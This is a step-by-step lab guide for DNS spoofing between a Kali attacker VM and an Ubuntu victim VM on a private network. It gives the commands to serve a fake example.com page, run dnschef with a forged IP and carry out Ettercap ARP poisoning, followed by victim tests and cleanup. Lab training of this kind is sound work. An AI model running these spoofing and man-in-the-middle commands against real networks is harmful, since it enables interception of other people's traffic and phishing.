# DNS Spoofing Lab — Step-by-Step

## Kali (Attacker)

### Create and serve fake page
sudo tee /var/www/html/index.html > /dev/null <<'HTML'
<html>
  <head><title>Fake Example.com</title></head>
  <body>
    <h1>Fake Example.com — Lab Page</h1>
    <p>Host: Kali (192.168.56.10)</p>
  </body>
</html>
HTML

sudo cp /var/www/html/index.html ~/dns-spoof-lab/configs/index.html
sudo chown $(whoami):$(whoami) ~/dns-spoof-lab/configs/index.html
sudo systemctl restart apache2

### Start dnschef
sudo python3 /opt/dnschef/dnschef.py --interface 192.168.56.10 --fakeip 192.168.56.10 --domain example.com

### Optional: Start Ettercap for ARP MITM
sudo sysctl -w net.ipv4.ip_forward=1
sudo ettercap -T -q -M arp:remote /192.168.56.20//

---

## Ubuntu (Victim)

### Verify connectivity
ping -c 3 192.168.56.10

### Flush DNS cache
sudo resolvectl flush-caches || sudo systemctl restart NetworkManager

### Test DNS resolution
nslookup example.com 192.168.56.10

### Open browser and visit
http://example.com

---

## Cleanup

### Kali
pkill -f dnschef.py || true
pkill -f ettercap || true
sudo systemctl stop apache2
sudo sysctl -w net.ipv4.ip_forward=0

### Ubuntu
sudo systemctl restart NetworkManager
